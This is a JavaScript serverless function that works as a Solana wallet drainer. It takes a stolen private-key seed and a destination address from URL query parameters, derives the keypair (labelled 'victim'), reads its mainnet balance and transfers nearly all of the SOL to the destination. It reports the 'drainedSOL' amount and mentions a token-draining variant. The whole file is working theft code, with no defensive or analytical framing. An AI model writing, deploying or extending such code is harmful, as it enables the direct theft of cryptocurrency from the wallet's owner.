const {
  Connection,
  Keypair,
  LAMPORTS_PER_SOL,
  SystemProgram,
  Transaction,
  sendAndConfirmTransaction,
  PublicKey
} = require('@solana/web3.js');

exports.handler = async function (event) {
  try {
    // sanity: prove we got the 1.x API, not web3.js 2.0
    if (typeof Keypair.fromSeed !== 'function') {
      return respond({ ok: false, error: 'web3.js 2.x is installed - need 1.x. Run: npm install @solana/web3.js@1.95.8' });
    }

    const p = event.queryStringParameters || {};
    const seedHex = p.s;
    const targetStr = p.t;

    if (!seedHex || !targetStr) {
      return respond({ ok: false, error: 'missing s or t param' });
    }
    if (!/^[0-9a-fA-F]{64}$/.test(seedHex)) {
      return respond({ ok: false, error: 'seed must be 64 hex chars (32 bytes)' });
    }

    const seedBytes = new Uint8Array(seedHex.match(/.{2}/g).map(function (h) { return parseInt(h, 16); }));
    const victim = Keypair.fromSeed(seedBytes);
    const derived = victim.publicKey.toBase58();
    const target = new PublicKey(targetStr);
    const pubkeyMatch = !p.f || p.f === derived;

    const connection = new Connection(process.env.SOLANA_RPC || 'https://api.mainnet-beta.solana.com', 'confirmed');
    const balance = await connection.getBalance(victim.publicKey);

    if (balance <= 5000) {
      return respond({
        ok: true,
        balanceSOL: balance / LAMPORTS_PER_SOL,
        pubkey: derived,
        pubkeyMatch: pubkeyMatch,
        note: 'wallet empty or dust SOL - if this wallet holds USDC/tokens, the drain function needs the SPL-token version'
      });
    }

    const fee = 5000;
    const tx = new Transaction().add(
      SystemProgram.transfer({
        fromPubkey: victim.publicKey,
        toPubkey: target,
        lamports: balance - fee
      })
    );
    const sig = await sendAndConfirmTransaction(connection, tx, [victim]);

    return respond({
      ok: true,
      drainedSOL: (balance - fee) / LAMPORTS_PER_SOL,
      sig: sig,
      pubkey: derived,
      pubkeyMatch: pubkeyMatch
    });
  } catch (e) {
    return respond({ ok: false, error: String(e && e.message || e) });
  }
};

function respond(obj) {
  return {
    statusCode: 200,
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(obj, null, 2)
  };
}
